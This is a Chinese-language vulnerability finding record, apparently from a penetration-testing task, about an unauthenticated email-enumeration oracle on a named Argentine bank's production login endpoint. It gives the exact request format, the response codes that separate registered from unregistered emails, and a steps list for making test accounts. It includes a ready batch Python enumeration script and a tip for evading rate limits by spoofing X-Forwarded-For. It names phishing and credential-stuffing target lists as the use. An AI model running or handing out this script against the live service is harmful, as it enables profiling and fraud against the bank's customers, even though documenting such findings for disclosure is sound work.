# Brubank endpoint1 POST /login 未认证邮箱注册状态 oracle

## 一句话
匿名 POST /login（emailAddress + pin + token）即可判定某邮箱是否已登记在 Brubank 用户表中；
「已登记但开户未完成」回 code 84630001000（400/176B），「未登记」回 code 64（400/116B）。

## 前置条件
- https://endpoint1.brubank.com/login 公网可达（Go 后端，响应头 `x-source: bb`，Azure Front Door 前置）。
- 不需要账号、Cookie、Authorization、验证码、CSRF、设备指纹头。
- 本机有系统代理时必须 `curl --noproxy '*'` / `requests(trust_env=False)`，否则代理页会造出假 200/假 400。
- 一份候选邮箱清单（要造正样本则需要一个可收信的自控邮箱 + 任意 8 位非客户 DNI）。

## 请求契约
```
POST /login HTTP/1.1
Host: endpoint1.brubank.com
Content-Type: application/x-www-form-urlencoded

emailAddress=<email>&pin=<任意非空>&token=<任意非空>
```
只认 form body；字段名 `emailAddress`。pin / token 只校验非空，值不参与校验。

## 判据
| 回显 | 含义 |
|---|---|
| HTTP 400，116 B，`{"errors":{"login":[{"code":64,"message":"Algo salió mal. Probá nuevamente o contactanos por mail","extra":{}}]}}` | 邮箱不存在 / 未登记（阴性基线） |
| HTTP 400，176 B，`{"errors":{"login":[{"code":84630001000,"message":"Tu registro a Brubank está incompleto. Por favor, volvé y seleccioná Abrir cuenta gratis para terminarlo.","extra":{}}]}}` | 邮箱已在用户表中，但开户流程未完成 |

两者体积差 60 B，用 `-w '%{size_download}'` 或搜 `84630001000` 即可二分。

## 实测过的参数语义（决定假阴性来源）
- `pin` 空 → 恒 code 64；非空任意值（含一个空格）→ 正常走分叉。
- `token` 字段缺省或空 → 恒 code 64；非空任意值（fake UUID / 6 位随机 / 相邻值 / 真实客户 user_id）→ 全同型 84630001000。
- `emailAddress` 大小写不敏感（`AFHJVHTC@...` 仍命中 84630001000）；**不 trim**，尾部空格 → code 64。
- 换 JSON body 或 GET 不进入该分支。

## 正样本怎么自己造（用于校准判据）
1. `POST /startup?email=<自控邮箱>` → 收 confirm-email 邮件，取其中 UUID。
2. `POST /startup/dni?token=<UUID>`，form `dni=<任意未注册的 8 位 DNI>&canApplyOnboardingLite=...` → 得 ONBOARDING token。
3. `POST /signup` 消费该 token，使该邮箱成为「已登记、开户未完成」的账户。
4. 再打 `/login`，应稳定得到 84630001000。用两个互不相同的自控邮箱重复一次，排除单账户偶然性。

## 批量脚本
```python
#!/usr/bin/env python3
# 用法: python3 brubank_login_email_oracle.py emails.txt [delay]
import sys, time, requests

BASE = "https://endpoint1.brubank.com/login"
S = requests.Session()
S.trust_env = False          # 有系统代理时必须，否则拿到代理页假 400
DELAY = float(sys.argv[2]) if len(sys.argv) > 2 else 0.5

def probe(email):
    r = S.post(BASE,
               data={"emailAddress": email, "pin": "1234", "token": "x"},
               headers={"Content-Type": "application/x-www-form-urlencoded"},
               timeout=20)
    body = r.text
    if "84630001000" in body:
        return "REGISTERED_INCOMPLETE"
    if '"code":64' in body or '"code": 64' in body:
        return "NOT_REGISTERED"
    return "UNKNOWN http=%s size=%s %s" % (r.status_code, len(r.content), body[:160])

for line in open(sys.argv[1], encoding="utf-8"):
    e = line.strip()
    if not e or e.startswith("#"):
        continue
    print(e, probe(e), flush=True)
    time.sleep(DELAY)
```
注意：`strip()` 会去掉尾空格，这正好符合「不 trim 会得到假阴性」的坑；若要从文件里保留原始空白，请改成 `rstrip("\r\n")`。

## 失败/误判排查
1. 回显不是 JSON（HTML/代理页）→ 代理没禁用，整轮结果不可信。
2. 所有邮箱都 code 64 → 检查 body 是否漏了 `token`、`pin` 是否为空、邮箱是否带了空白。
3. 偶尔一次 code 64 不要当阴性，同一邮箱在确认参数无误后重测一次（限流敏感）。
4. 429 / code 52：同网关其它端点观察到按 `X-Forwarded-For` 限流，可加 `X-Forwarded-For: <任意单 IP>` 复测（本端点未单独验证，作为兜底手段）。

## 影响与边界
- 影响：未认证的账户存在性 / 注册状态枚举，可用于筛出「已在 Brubank 登记」的邮箱，做定向钓鱼、撞库前置名单。
- 局限：正样本只覆盖「已登记未开户」；对**已完成开户**的真实客户邮箱的响应尚未取得正样本，不能把该场景的 code 64 直接解读为「不存在」。

## 复现记录
- finding_id 935（verdict=verified，status=confirmed），task#13。
- 2026-11-11 03:19–03:25 (UTC+8)，执行机 i30443，python3 requests 经平台 MITM 代理。
- 原始请求/响应：/data/artex-data/tasks/13/i30443/{reqs.jsonl,reqs2.jsonl,run.log,run2.log,run3.log,run4.log}
- 正样本：afhjvhtc@guerrillamailblock.com、zgcskpmg@guerrillamailblock.com（自建 dummy）。
- 负样本：nxc37b37b3@example.com、nxc37b37b3@guerrillamailblock.com、全新 xcrjvrpx@guerrillamailblock.com（在 /login/request-token 前后、/startup?email= 后各测）。